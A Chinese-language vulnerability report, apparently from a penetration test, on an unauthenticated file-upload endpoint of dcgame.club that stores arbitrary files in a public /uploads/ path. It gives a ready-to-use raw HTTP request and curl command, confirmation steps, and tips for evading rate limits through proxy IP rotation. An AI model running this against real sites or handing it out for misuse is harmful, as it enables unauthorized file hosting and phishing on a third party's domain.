# dcgame.club /api/player-app/apply 未鉴权 multipart 文件上传（任意内容/任意声明 Content-Type 被接收，落盘公开 /uploads/）

## 原理
打手入驻申请接口 /api/player-app/apply 不做任何鉴权（无 Cookie/Token 即可提交），且对上传文件只做宽松校验：以文本文件、任意声明的 Content-Type 提交均被接收。服务端将语音文件按 `/uploads/voice-<epoch_ms>-<8位hex>.<客户端扩展名>` 落盘，该目录由 Express static 匿名公开（Content-Type 按扩展名返回，实测 .mp3 → audio/mpeg，cache-control: public, max-age=2592000, immutable）。攻击者可未登录把任意内容的文件托管到可信主域路径下。

## 前置条件
- 无需账号/会话，匿名可达（零 Cookie/Authorization 头）。
- 业务校验：age 必填且需在 18-60 之间，否则返回 `{"code":1,"msg":"年龄需在18-60岁之间（未成年人禁止入驻）"}`（该校验本身同样无鉴权可触发）。
- 频控：同一 IP 连续约 3 次提交后返回 `{"code":1,"msg":"提交太频繁，请稍后再试"}`，等待约 2 分钟未自动解除；高频测试请控制节奏或用代理池换出口。

## 请求（multipart，字段名 file）
```
POST /api/player-app/apply HTTP/2
Host: <TARGET>
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="nickname"

probe9771a
------X
Content-Disposition: form-data; name="age"

25
------X
Content-Disposition: form-data; name="gender"

男
------X
Content-Disposition: form-data; name="region"

CN
------X
Content-Disposition: form-data; name="intro"

x
------X
Content-Disposition: form-data; name="file"; filename="benign.txt"
Content-Type: image/jpeg

hello-benign-9771
------X--
```

curl 等价命令：
```bash
curl -sk --noproxy '*' -X POST https://<TARGET>/api/player-app/apply \
  -F 'nickname=probe9771a' -F 'age=25' -F 'gender=男' -F 'region=CN' -F 'intro=x' \
  -F 'file=@benign.txt;type=image/jpeg'
```

## 判据（三步确认）
1) 提交成功：HTTP 200 `{"code":0,"msg":"success","data":"申请已提交！请等待后台审核（语音介绍将随申请一并供审核试听），通过后即可登录接单"}` —— 证明接口无鉴权、且非 audio/* 声明与文本内容的文件同样被接收。
2) 拿落盘 URL：`GET /api/players`（公开接口）→ data[] 中出现 `"voice_url":"/uploads/voice-<epoch_ms>-<8位hex>.<ext>"`。
3) 公开可读：匿名 `HEAD /uploads/voice-<epoch_ms>-<hex>.<ext>` → HTTP/2 200，content-type: audio/mpeg，content-length 与上传文件一致 —— 证明文件落盘于无鉴权公开的 /uploads/，Content-Type 由扩展名决定（实测 142885B）。

## 效果
未登录写入任意内容的文件并托管在可信主域 /uploads/ 路径下，可作为钓鱼/内容托管/同域资源引用点。

## 边界与证伪条件（重要）
- 后台打手管理页用 `new Audio(voice_url)` 播放语音、不渲染 HTML：即便能上传 .html 也无法直接 XSS 打后台。仅当后续观察到 /uploads/ 下 .html 以 text/html 返回且被后台/运营以链接方式打开时，该结论才需修正。
- filename 路径穿越、空字节、超长文件名、扩展名保留等深入测试因触发频控未能执行（非原理性失败），待复测。
- 频控约 2 分钟未自动解除，可能是更长的窗口或按 IP 计数累积。

## 失败常见原因
- `{"code":1,"msg":"提交太频繁，请稍后再试"}` → 同 IP 频控：换代理出口 IP，或放慢节奏（>2min 未必解除）。
- `{"code":1,"msg":"年龄需在18-60岁之间（未成年人禁止入驻）"}` → 补上/修正 age 字段（18-60 整数）。
- 落盘文件名不可预测：不靠猜，直接从 GET /api/players 的 voice_url 字段读回。